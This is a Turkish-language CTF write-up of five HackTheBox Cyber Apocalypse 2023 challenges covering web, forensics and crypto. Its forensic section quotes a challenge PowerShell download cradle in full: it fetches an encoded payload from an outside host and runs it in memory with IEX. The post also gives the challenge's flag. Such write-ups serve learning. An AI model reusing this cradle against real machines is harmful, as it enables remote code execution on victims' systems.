 HTB's Cyber Apocalypse 2023 - The Cursed Mission

Bu yazımda Hackthebox'un düzenlemiş olduğu CTF'teki çözmüş olduğum soruları paylaşacağım.

**WEB**
1)Trapped Source
Pin kodunu atlamak için istemci tarafında ki uygulamanın kaynak koduna baktım.
Script.js dosyasından nasıl çalıştığını görebiliriz

![trapped_source](https://user-images.githubusercontent.com/78598550/227926227-4b1159b3-b341-4913-88e7-15a826c6acc1.png)

uygulama, doğru pin olması durumunda sağladığımız pin ile bir gönderi isteği gönderen checkPin işlevini çağırır. Pin doğrulaması istemci tarafında yapılır, böylece pini tarayıcı konsolundan kolayca okuyabiliriz.

![correct_pin](https://user-images.githubusercontent.com/78598550/227926395-ed1f860d-4966-4db2-87e4-5a4045114b6f.png)

Doğru Pin kodunu girdik ve bu sayede bayrağa ulaşmış oluyoruz.

![trapped_source_flag](https://user-images.githubusercontent.com/78598550/227926673-f0a6a438-2770-403e-ace5-75f0bafdec42.png)

**WEB**
2)GunHead 
Öncelikle verilen adrese gittim ve beni bir web sayfası karşıladı.
Bu sayfanın kendine ait konsolu olduğunu ve belirli komutlar belirlediğini keşfettim.

![gunhead_intro](https://user-images.githubusercontent.com/78598550/227927377-61662894-54e2-4ea2-b28e-6b20830b6d7d.png)

Vermiş olduğu komutları denedim fakat çok bir sonuca ulaşamadım.

Kaynak koda bakınca mvc mimarisi kullandığını farkettim ve injection saldırıları yapabileceğim aklıma geldi.

Ve  kod injection denedim flag değerine ulaştım.
![gunhead_sol](https://user-images.githubusercontent.com/78598550/227928169-158ec322-a7cd-4824-ada8-bc85e39660ff.png)

**FORENSIC**
3)Alien Cradle
Bu soruda crasle.ps1 adlı script dosyasını açıp kodun içinde bölümlendirildiğini farkedip birleştirdim ve flage ulaştdım oldukça kolaydı.

`if([System.Security.Principal.WindowsIdentity]::GetCurrent().Name -ne 'secret_HQ\Arth'){exit};$w = New-Object net.webclient;$w.Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;$d = $w.DownloadString('http://windowsliveupdater.com/updates/33' + '96f3bf5a605cc4' + '1bd0d6e229148' + '2a5/2_34122.gzip.b64');$s = New-Object IO.MemoryStream(,[Convert]::FromBase64String($d));$f = 'H' + 'T' + 'B' + '{p0w3rs' + 'h3ll' + '_Cr4d' + 'l3s_c4n_g3t' + '_th' + '3_j0b_d' + '0n3}';IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd();`

HTB{p0w3rsh3ll_Cr4dl3s_c4n_g3t_th3_j0b_d0n3}

**FORENSIC**
4)Plaintext Treasure
Bize verilen pcap dosyasında flag değerine ulaşmamız isteniyordu. Wireshark ile açıp incelemeye başladım.TCP Bağlantıları boyunca HTTP paketlerinin gittiğini gözlemledim ve sadece http paketleri görüntüle filtresi uyguladım.

HTTP isteklerinin önemli kısmının POST metodu aracılığıyla gönderilir ve wireshark üzerinden sadece http paketi ve post isteği olanları görüntüleyen filtre uyguladım.
http.request.method == "POST"
![capture_post](https://user-images.githubusercontent.com/78598550/227930685-c2f88f0a-3e54-49d2-97b9-0c5c59284749.png)
![capture_post (1)](https://user-images.githubusercontent.com/78598550/227930752-07c21afc-4a8c-4e68-bf9d-d2ad9414cc0d.png)
Ve geriye kalan paketleri incelediğimde flag değerine ulaşmış oldum.
![capture_flag](https://user-images.githubusercontent.com/78598550/227931055-e55028ae-35de-4142-a3ba-7cff3c8bc48a.png)

**Crypto**
5)Ancient Encodings
Bu challenge'da bize bir pyhton betiği verir ve bir tanede output.txt dosyası verir. 
Output dosyasının gizlenmiş olduğu çok açık ve çok sevdiğim araç olan cyberchefe girdim ve şifrelenmiş veriyi decrypt ettim ve flag değerine ulaşmış oldum.

![decoding](https://user-images.githubusercontent.com/78598550/227931728-622f785b-94b4-4b24-96ec-a008b96485f2.png)




